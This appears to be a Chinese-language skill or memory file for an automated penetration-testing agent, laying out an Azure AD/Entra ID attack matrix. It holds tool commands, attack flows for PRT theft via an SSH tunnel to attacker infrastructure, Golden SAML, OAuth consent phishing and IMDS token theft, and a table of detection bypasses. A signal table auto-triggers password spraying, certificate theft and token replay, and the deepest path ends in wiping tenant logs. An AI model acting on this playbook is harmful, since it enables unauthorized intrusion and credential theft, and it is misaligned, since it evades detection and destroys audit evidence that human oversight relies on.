---
name: ""
metadata: 
  node_type: memory
  originSessionId: 74682b14-a20a-4700-8e68-13dde76342ed
---

# Azure AD / Entra ID 攻击全矩阵 v1.0
- **type**: project
- **related**: cloud-iam-deep-skill, m365-entra-attack, okta-attack, cloud-metadata-ssrf-exploit
- **Why**: 身份是云安全的"新内核"——68%的云泄露涉及身份攻击。Azure AD/Entra ID是企业身份的枢纽，控制Azure/M365/第三方SaaS的访问。渗透测试中，Azure AD的控制=企业的控制。多数团队只知枚举不知利用链，本skill补齐端到端攻击路径。
- **How to apply**: 扫描发现Azure AD租户→ROADtools枚举→BloodHound/AzureHound路径分析→Stormspotter图谱可视化→按信号表自动触发对应攻击。结合Burp/Yakit/Chrome三件套联动，分L1-L4深度递进。

---

## 1. 工具链全景

### 1.1 ROADtools (Dirk-jan Mollema)
Azure AD/Entra ID枚举和令牌操纵的首选工具。

| 组件 | 功能 | 关键命令 |
|------|------|----------|
| **roadrecon** | 枚举Entra ID(用户/组/角色/设备/SP/应用)，输出SQLite DB+Web UI | `roadrecon gather` / `roadrecon gui` |
| **roadtx** | OAuth 2.0/OIDC令牌获取和交换，设备注册持久化 | `roadtx gettokens` / `roadtx device` |
| **roadlib** | 底层认证和API请求核心库 | (依赖库) |

**MITRE ATT&CK映射**: T1098.005(设备注册持久化) / T1550(令牌重用) / T1087(账户发现)

**检测规避**:
- Microsoft Graph API迁移(`-mg` flag)绕过Azure AD Graph退役检测
- 设备代码流用于钓鱼绕过MFA
- 社区fork已有完整Microsoft Graph API支持(主分支稍旧)

### 1.2 MicroBurst (Karl Fosaaen / NetSPI)
PowerShell Azure安全评估套件。

| 模块 | 功能 | 命令 |
|------|------|------|
| Get-AzureDomainInfo | 域信息收集 | `Get-AzureDomainInfo` |
| Get-AzureStorageContainer | 存储容器枚举 | `Get-AzureStorageContainer -IncludeAll` |
| Get-AzureRolePermissions | 角色权限枚举 | `Get-AzureRolePermissions` |
| Invoke-EnumerateAzureSub | 订阅枚举 | `Invoke-EnumerateAzureSubScripts` |
| Get-AzureAutomationCred | 自动化账号凭据 | `Get-AzureAutomationCredential` |

**检测**: Azure Defender生成"MicroBurst exploitation toolkit used to enumerate resources"警报(T1526)

### 1.3 PowerZure (Hausec)
Azure后利用和权限提升自动化。

| 功能 | 命令 |
|------|------|
| 存储枚举 | `Get-AzureStorageContainer -All` |
| 资源勘探 | `Get-AzureResource` |
| 角色枚举 | `Get-AzureRole` |
| Run命令执行 | `Invoke-AzureRunCommand` |

**检测**: Azure Defender可检测PowerZure枚举存储容器/共享/表的签名

### 1.4 Stormspotter (Microsoft Azure Red Team)
基于图谱的Azure资源和攻击路径可视化。

```bash
# Stormspotter后端
stormspotter --secrets

# Stormspotter前端
firefox http://localhost:9091

# 数据收集
python3 stormspotter.py
```

- 构建Azure资源和服务的关系图
- 识别攻击路径(谁可以访问什么→从A到B的最短路径)
- 枚举跨资源组的权限链

### 1.5 AzureHound (SpecterOps)
BloodHound数据导出器——将Azure AD数据喂入BloodHound进行攻击路径分析。

```bash
AzureHound --tenant-id <tenant-id> --client-id <client-id> --secret <secret>
```

### 1.6 其他关键工具

| 工具 | 用途 | 来源 |
|------|------|------|
| **Azurite** | Azure安全评估 | Azurite |
| **Sparrow** | Azure环境检测 | CrowdStrike |
| **SkyArk** | Azure特权账户发现 | CyberArk |
| **MSOLSpray** | O365密码喷洒 | GitHub |
| **MFASweep** | MFA状态枚举 | GitHub |
| **adconnectdump** | AD Connect凭据转储 | GitHub |
| **o365creeper** | O365用户枚举 | GitHub |
| **CloudBrute** | 云基础设施发现 | GitHub |
| **AADInternals** | Azure AD管理/攻击 | PowerShell模块 |
| **365-Stealer** | Illicit Consent Grant自动化 | Altered Security |
| **ROADToken** | PRT令牌提取 | Dirk-jan Mollema |
| **Cazadora** | OAuth恶意应用检测(开源) | Huntress |

---

## 2. 五大核心攻击

### 2.1 Pass-the-PRT (Primary Refresh Token)
**本质**: PRT是Entra ID颁发的特殊令牌，允许在设备加入后为**任何**Entra ID认证服务铸造令牌。
**攻击者条件**: 已攻陷Entra ID加入设备(或远程CDP接入)

**攻击流程**:
```
1. 攻陷设备 → 提取浏览器x-ms-RefreshTokenCredential cookie
2. 从攻击者控制的主机重放令牌
3. 绕过密码和MFA → 认证到Azure Portal/Outlook/SharePoint
```

**远程利用**(CDP隧道):
```bash
# 目标设备上启动Edge headless模式(远程调试端口9222)
# SSH隧道到攻击者基础设施
ssh -L 9222:localhost:9222 attacker@target

# 通过CDP提取PRT(无需在目标上落地工具)
# 使用ROADToken或RequestAADRefreshToken
```

**工具**: ROADToken / RequestAADRefreshToken(Antzakovic fork, LLVM混淆版) / AADInternals(`Get-AADIntUserPRTToken`) / pypykatz

**持久化**: 将PRT cookie加载到浏览器后，运行`az login`即可获得持久的Azure CLI访问

**Microsoft回应**: MSRC标记为"按设计工作"——5分钟nonce被视为充分缓解(但忽略了设备绑定令牌被盗的问题)

### 2.2 Pass-the-Certificate
**本质**: 滥用Azure AD/Entra ID中基于证书的认证，使用窃取或伪造的证书作为服务主体或用户进行认证。

**攻击流程**:
```
1. 窃取/转储证书私钥(从AD FS/AD CS)
2. 使用证书认证到Entra ID作为服务主体或用户
3. 横向移动到其他租户或从云到本地
```

**CARTP认证课程关键技术**: 租户间移动、云到本地(Cloud→On-Prem)、本地到云(On-Prem→Cloud)

### 2.3 Golden SAML
**本质**: 窃取AD FS令牌签名证书→伪造SAML令牌→认证为**任何**Azure AD账户(包括全局管理员)。

**攻击流程**:
```
1. 窃取AD FS的token-signing证书私钥
2. 使用证书伪造SAML断言，指定任意用户(如Global Admin)
3. 用伪造的SAML令牌认证到Entra ID
4. 设置OAuth持久化(恶意服务主体+高权限)
5. 邮件访问、数据窃取、Graph API侦查
```

**检测方法**:
| 步骤 | 日志来源 | 检测内容 |
|------|----------|----------|
| 1 | Windows安全事件 | 证书导出事件(Event ID 4662) |
| 2 | Entra ID登录日志 | `tokenIssuerThumbprint`异常变化 |
| 3 | Sign-in日志 | 联合登录+外国IP+"Single Factor"认证 |
| 4 | 审计日志 | 新建可疑服务主体/应用权限 |
| 5 | 邮件审计 | 邮件转发规则到外部域 |

### 2.4 Illicit Consent Grant (ICG)
**本质**: 注册多租户应用→请求高风险委托权限→钓鱼用户授权→获取访问令牌+刷新令牌→持续访问M365数据。

**攻击流程**:
```
1. 攻击者在自己的Azure AD租户注册多租户应用
2. 配置高风险权限(Mail.Read/Files.ReadWrite.All/offline_access)
3. 发送钓鱼邮件 → 用户点击 → 跳转到login.microsoftonline.com真实授权页
4. 用户授权 → 攻击者获取authorization_code → 兑换access_token+refresh_token
5. 使用refresh_token长期访问用户数据(90天+)
```

**为何在2025年依然危险**:
| 因素 | 说明 |
|------|------|
| MFA绕过 | 授权发生在认证之后；令牌重用时MFA不触发 |
| 看起来合法 | 使用login.example.com——无恶意域名/附件 |
| 长期持久化 | 带offline_access的refresh_token可达90天+ |
| 检测困难 | 无密码喷洒/暴力破解/恶意软件——需深度审计日志分析 |
| 成功率>50% | Proofpoint 2025数据，平均停留时间76天 |

**2025年真实攻击**:
- **Tycoon钓鱼即服务**: 创建50+仿冒M365应用(Adobe Sign/DocuSign/SharePoint)，使用真正Entra ID OAuth授权页
- **Unicode绕过应用名伪造(Varonis, 2025年4月/10月修复)**: 使用不可见Unicode字符伪造"Azure Portal"或"Microsoft Teams"应用名称
- **365-Stealer工具**: Python3全自动化ICG攻击(邮件读取/转发规则/OneDrive后门/文件窃取/CLI+Web UI)

**高风险权限Scopes**:
| Scope | 影响 |
|-------|------|
| `Mail.Read` | 读取所有邮件(含已删除) |
| `Mail.ReadWrite` | 读/写/删/转发邮件 |
| `Files.ReadWrite.All` | 全部OneDrive文件访问 |
| `User.ReadWrite.All` | 修改用户属性(含管理员角色分配) |
| `Directory.ReadWrite.All` | 全目录读/写——横向移动 |
| `offline_access` | 通过refresh_token维持持久访问 |
| `MailboxSettings.ReadWrite` | 创建邮件转发规则 |

### 2.5 Managed Identity (托管标识) Abuse
**本质**: 利用Azure IMDS端点窃取托管标识令牌→横向移动→Key Vault/Storage/SQL数据窃取。

**攻击流程**:
```
1. 在Azure VM上获得代码执行(RCE/SSRF/SSH/RunCommand)
2. 查询IMDS端点获取令牌：
   GET http://<IP>/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://example.com
   Header: Metadata: true
3. 使用令牌访问该标识有权限的Azure资源
4. 身份链攻击：VM A(低权限)→VM Contributor→VM B(高权限标识)→Key Vault Administrator→窃取所有Secret
```

**Storm-2949真实攻击(Microsoft, 2026年5月)**:
- 社会工程+SSPR滥用→Entra ID账户沦陷
- Azure控制面操作(publish profiles/Key Vault/RunCommand/VMAccess扩展)
- 尝试通过RunCommand窃取IMDS令牌→访问Key Vault Secret
- 横移到M365/Azure Storage/SQL/Key Vault

**CVE-2026关键漏洞**:
| CVE | 描述 | 评分 |
|-----|------|------|
| CVE-2026-42602 | OpenTelemetry Azure认证扩展未验证JWT签名——令牌重放全生命周期有效 | 8.1 |
| CVE-2026-46354 | Coder: PKCS#7签名绕过——无需认证即可伪造vmId窃取Agent令牌 | 高危 |

**检测逻辑(KQL)**:
```kusto
AzureActivity
| where principalType == "ServicePrincipal"
| where InitiatedBy contains "resourcegroups"
// 过滤托管标识跨资源访问
```
配合:
```kusto
AADManagedIdentitySignInLogs
| where UserAgent contains "Imds"
// 确认通过IMDS获取令牌
```

---

## 3. Stormspotter 图谱化攻击路径分析

### 3.1 数据收集与图谱构建
```bash
# 1. AzureHound导出数据
AzureHound -d

# 2. 导入BloodHound
SharpHound/AzureHound采集器

# 3. Stormspotter可视化
stormspotter backend
stormspotter frontend
```

### 3.2 关键攻击路径查询
BloodHound/Stormspotter中需重点查询:
- **谁是全局管理员?** → 谁是域管理员?
- **哪些托管标识有Key Vault访问权限?** → 哪些VM/App Service使用该标识?
- **哪些服务主体有Directory.ReadWrite.All?** → 能否提升到全局管理员?
- **哪些用户是Application Administrator?** → 能否为其他SP添加凭据?
- **跨租户信任关系** → 外部访客用户有哪些权限?

### 3.3 权限提升最短路径
```
Application Administrator
  └─→ 为高权限SP创建凭据
      └─→ 继承SP的Graph API权限
          └─→ RoleManagement.ReadWrite.Directory
              └─→ 提升为Global Admin
```

---

## 4. 攻击矩阵总览

### 4.1 枚举阶段
| 技术 | 工具 | 目标 |
|------|------|------|
| 用户枚举 | o365creeper | 验证用户是否存在 |
| 租户枚举 | CloudBrute | 发现云租户基础设施 |
| 目录枚举 | roadrecon | 用户/组/角色/设备/SP/应用 |
| 权限枚举 | MicroBurst | 角色RBAC权限发现 |
| 存储枚举 | PowerZure | 存储容器/共享/表发现 |
| 图谱分析 | AzureHound+BloodHound | 攻击路径识别 |
| 可视化 | Stormspotter | 资源关系拓扑 |

### 4.2 信息收集阶段
| 技术 | 工具 | 目标 |
|------|------|------|
| 完整目录转储 | roadrecon | SQLite全量数据→Web UI分析 |
| 安全评估 | Azurite | 配置缺陷发现 |
| 威胁检测 | Sparrow(CrowdStrike) | 攻击痕迹查找 |
| 特权用户发现 | SkyArk(CyberArk) | 高价值目标识别 |
| 凭据喷洒 | MSOLSpray | 测试弱密码 |
| MFA枚举 | MFASweep | 识别无MFA用户 |

### 4.3 横向移动阶段
| 技术 | 工具 | 目标 |
|------|------|------|
| Pass-the-PRT | ROADToken/AADInternals | 令牌重放→MFA绕过 |
| Pass-the-Certificate | certipy/adconnectdump | 证书认证→租户跨越 |
| 托管标识链 | MicroBurst/custom | IMDS令牌窃取→横移 |
| CI/CD滥用 | AzureDevOps API | Pipeline凭据窃取 |
| 跨租户移动 | 自定义脚本 | 外部B2B用户提权 |

### 4.4 利用阶段
| 技术 | 工具 | 目标 |
|------|------|------|
| Golden SAML | AADInternals/custom | AD FS证书→身份伪造 |
| Illicit Consent Grant | 365-Stealer/custom | OAuth钓鱼→持久化 |
| Managed Identity滥用 | MicroBurst/custom | Key Vault/Storage/SQL |
| AD Connect转储 | adconnectdump | 本地AD凭据窃取 |
| AzureADLateralMovement | AzureADLateralMovement | 跨服务横向移动 |

### 4.5 持久化阶段
| 技术 | 工具 | 说明 |
|------|------|------|
| 设备注册 | roadtx | 添加攻击者控制的设备 |
| 服务主体凭据 | MicroBurst | SP添加凭据→永久后门 |
| OAuth应用 | 365-Stealer | 刷新令牌90天+ |
| 动态组 | Entra ID管理 | 自动加组→自动提权 |
| 混合身份滥用 | AADInternals | AD FS→Entra ID持久化 |
| Golden SAML | AADInternals | 联合身份伪造(永不过期) |

---

## 5. 自动触发信号表

| 信号 | 检测位置 | 触发动作 | 优先级 |
|------|----------|----------|--------|
| 发现Azure AD租户(/common/oauth2端点) | Burp MITM/Yakit | 运行roadrecon gather全量枚举 | P0 |
| 发现login.example.com | Burp MITM | 提取tenant-id→o365creeper用户枚举 | P0 |
| 发现graph.microsoft.com调用 | Burp MITM | 提取access_token→检查权限范围 | P1 |
| 发现Azure VM/App Service | Burp MITM | 测试IMDS端点SSRF→Managed Identity令牌 | P0 |
| 发现Azure Blob存储(.example.com) | Burp MITM | MicroBurst Get-AzureStorageContainer | P1 |
| 发现Azure DevOps | Burp MITM/Yakit | CI/CD凭据枚举+AzureDevOps API探测 | P1 |
| 发现OAuth回调端点(/auth/callback) | Burp MITM | ICG模拟+OAuth权限分析 | P1 |
| 发现AD FS端点(/adfs) | Burp MITM/Yakit | Golden SAML检测→AD FS证书窃取尝试 | P0 |
| 发现SSL VPN(Azure AD App Proxy) | Burp MITM | Pass-the-PRT测试→COOKIE重放 | P0 |
| 发现Azure Functions | Burp MITM | 函数代码泄露/跨租户AccessKey重用 | P2 |
| Azure默认凭据发现 | Yakit端口扫描 | MSOLSpray喷洒+默认密码爆破 | P1 |
| 发现Azure Key Vault DNS模式 | Yakit HTTP流量 | Managed Identity令牌→KV访问 | P0 |
| 发现Azure AD Joined设备 | Chrome屏幕 | ROADToken提取PRT→远程认证 | P0 |
| 访问令牌泄露(Git/JS/HTML) | Chrome/Yakit | 令牌直接重放→资源访问+权限枚举 | P0 |
| 发现.microsoft.com域名子域 | Chrome/子域枚举 | AzureHound+BloodHound攻击路径分析 | P1 |
| 发现Service Principal secret | Yakit/JS分析 | 使用SP secret→目录读写+token获取 | P0 |
| 发现Azure DevOps Pipeline Token | Chrome/Yakit | CI/CD管道漏洞→云凭证窃取 | P0 |
| 发现Azure AD B2B协作 | Burp/Yakit | 访客用户提权→跨租户攻击 | P1 |
| 发现Azure Cache for Redis | Yakit端口扫描 | Redis→VMSS→托管标识链 | P2 |

---

## 6. 防御检测与绕过

### 6.1 Microsoft检测机制
- **Azure Defender for Cloud**: T1526(Cloud Service Discovery)自动检测
- **Microsoft Defender for Cloud Apps(OAuth治理)**: 应用风险评分
- **Entra ID Identity Protection**: 风险用户/风险登录检测
- **Microsoft Sentinel**: KQL检测规则+UEBA

### 6.2 攻击侧绕过策略
| 防御 | 绕过 |
|------|------|
| Token Protection(令牌保护) | 复制完整的设备绑定令牌 |
| Conditional Access(条件访问) | 使用设备码流→非托管设备 |
| PIM(Privileged Identity Management) | 利用JIT激活窗口→在激活期间攻击 |
| MFA | 使用OAuth consent流绕过(ICG) |
| IP限制 | 使用Azure自身出口IP(VPN→Azure VM隧道) |
| Azure AD Graph退役 | 使用社区fork mgraph分支 |

---

## 7. L1-L4 深度递进攻击路径

### L1 (基础枚举)
```
Tenant发现→roadrecon gather→用户/组/角色枚举→Storage/MicroBurst扫描
```

### L2 (中等深度)
```
AzureHound→BloodHound攻击路径→Stormspotter可视化→MSOLSpray喷洒→无MFA用户发现
```

### L3 (高深度)
```
Pass-the-PRT→Pass-the-Certificate→ICG 365-Stealer→Managed Identity IMDS→Key Vault窃取
```

### L4 (完全控制)
```
Golden SAML→AD FS证书窃取→AD Connect转储→混合身份持久化→跨租户完全控制→全租户日志清理
```

---

## 8. 关联知识库

| 关联Skill | 说明 |
|-----------|------|
| cloud-iam-deep-skill | 跨云IAM深度——AWS/Azure/GCP统一视角 |
| m365-entra-attack | M365专门攻击——Exchange/SharePoint/Teams |
| okta-attack | Okta IDP攻击——SAML/OIDC联合身份 |
| cloud-metadata-ssrf-exploit | 元数据端点SSRF——IMDSv1/v2绕过 |
| cloud-bucket-takeover | 云存储接管——Blob/OSS/S3 |
| cicd-secrets-firebase-k8s | CI/CD+Firebase+K8s密钥泄露 |
